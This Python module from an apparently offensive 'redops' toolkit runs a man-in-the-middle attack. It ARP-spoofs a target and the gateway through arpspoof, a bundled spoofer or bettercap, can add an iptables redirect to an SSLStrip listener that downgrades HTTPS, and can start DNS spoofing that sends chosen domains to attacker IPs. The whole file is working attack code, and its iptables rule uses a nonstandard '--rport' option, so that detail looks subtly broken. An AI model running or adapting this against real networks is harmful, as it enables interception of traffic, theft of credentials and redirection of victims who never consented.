"""Hijack / MITM attack: ARP spoofing + optional SSLStrip + DNS/iptables glue.

Engine preference order (graceful degradation):
  1. arpspoof (dsniff package)
  2. bundled python ARP spoofer (raw sockets, stdlib only, needs root)
  3. bettercap (if packaged)

Without root, ARP spoofing cannot work on Android - the module records a
clear degraded finding instead of failing silently.
"""

import shutil
import sys
import threading

from .. import runner
from ..config import PROJECT_ROOT, TMP_DIR

BUNDLED_SPOOFER = PROJECT_ROOT / "redops" / "tools" / "bundled_arpspoof.py"
BUNDLED_SSLSTRIP = PROJECT_ROOT / "redops" / "tools" / "sslstrip.py"
BUNDLED_DNS_SPOOFER = PROJECT_ROOT / "redops" / "tools" / "bundled_dnsspoof.py"


def _pick_engine():
    if shutil.which("arpspoof"):
        return "dsniff"
    if BUNDLED_SPOOFER.exists():
        return "bundled"
    if shutil.which("bettercap"):
        return "bettercap"
    return None


def _iptables_redirect(app, port: int, on: bool):
    if not shutil.which("iptables"):
        return False
    action = "-A" if on else "-D"
    cmd = ["iptables", "-t", "nat", action, "PREROUTING",
           "-p", "tcp", "--rport", "80", "-j", "REDIRECT", "--to-port", str(port)]
    res = runner.run(cmd, timeout=10)
    return res.ok


def run_mitm(app, target_ip: str, gateway_ip: str, iface: str,
             sslstrip: bool = True, duration: int = 0, dns_rules=None):
    session = app.session
    session.section("ATTACK: HIJACK / MITM")
    session.kv("mitm_target", target_ip)
    session.kv("mitm_gateway", gateway_ip)
    session.kv("mitm_iface", iface)

    engine = _pick_engine()
    if engine is None:
        session.event("mitm: no ARP engine available - run setup (menu 9)", "WARN")
        session.finding("mitm", "FAILED: no ARP spoofing engine installed")
        return False

    if not app.caps.get("root"):
        session.event("mitm: no root - ARP spoofing needs raw sockets; "
                      "this will likely fail (degraded mode)", "WARN")

    session.event(f"mitm: engine = {engine}")
    if engine == "dsniff":
        spoof_cmd = ["arpspoof", "-i", iface, "-t", target_ip, "-r", gateway_ip]
    elif engine == "bundled":
        spoof_cmd = [sys.executable or "python3", str(BUNDLED_SPOOFER),
                     "-i", iface, "-t", target_ip, "-g", gateway_ip]
    else:  # bettercap
        spoof_cmd = ["bettercap", "-iface", iface, "-eval",
                     f"set arp.spoof.targets {target_ip},{gateway_ip}; "
                     "set arp.spoof.fulldiff true; arp.spoof.on"]

    # optional sslstrip listener + iptables redirect
    ssl_proc_stop = threading.Event()
    redirect_added = False
    if sslstrip and BUNDLED_SSLSTRIP.exists():
        port = int(app.config.get("attack", "mitm_port", 8080))
        redirect_added = _iptables_redirect(app, port, on=True)
        session.event(f"mitm: sslstrip listener on :{port} "
                      f"(iptables redirect {'ON' if redirect_added else 'OFF'})")

        def _ssl_worker():
            runner.run_stream(
                [sys.executable or "python3", str(BUNDLED_SSLSTRIP),
                 "--listen", str(port)],
                on_line=lambda ln: session.tool_line("[sslstrip] " + ln),
            )
        t = threading.Thread(target=_ssl_worker, daemon=True)
        t.start()

    # optional DNS spoofing (bundled dnsspoof replacement; dsniff is gone
    # from Termux repos). Needs root to bind UDP/53.
    if dns_rules:
        if BUNDLED_DNS_SPOOFER.exists() and app.caps.get("root"):
            map_str = ",".join(f"{d}={ip}" for d, ip in dns_rules.items())

            def _dns_worker():
                runner.run_stream(
                    [sys.executable or "python3", str(BUNDLED_DNS_SPOOFER),
                     "--map", map_str],
                    on_line=lambda ln: session.tool_line("[dnsspoof] " + ln),
                )
            threading.Thread(target=_dns_worker, daemon=True).start()
            session.event(f"mitm: DNS spoof active for "
                          f"{len(dns_rules)} domain rule(s)")
        else:
            session.event("mitm: DNS spoof needs root (bind UDP/53) - skipped",
                          "WARN")

    timeout = duration if duration and duration > 0 else None
    label = f"{duration}s" if timeout else "until stopped"
    session.event(f"mitm: spoofing {target_ip} <-> {gateway_ip} for {label} ...")

    try:
        code, cancelled, _ = runner.run_stream(
            spoof_cmd, timeout=timeout,
            on_line=lambda ln: session.tool_line(ln),
        )
    finally:
        ssl_proc_stop.set()
        # stop the sslstrip/dnsspoof worker subprocesses too (they are
        # registered with the runner; nothing else is live at this point)
        runner.kill_active_processes(0.5)
        if redirect_added:
            _iptables_redirect(app, int(app.config.get("attack", "mitm_port", 8080)),
                               on=False)
            session.event("mitm: iptables redirect removed", "OK")

    if cancelled:
        session.event("mitm: stopped by user", "OK")
    session.finding("mitm",
                    f"ARP spoof {'stopped by user' if cancelled else 'finished'}: "
                    f"{target_ip} <-> {gateway_ip} via {engine}")
    return True
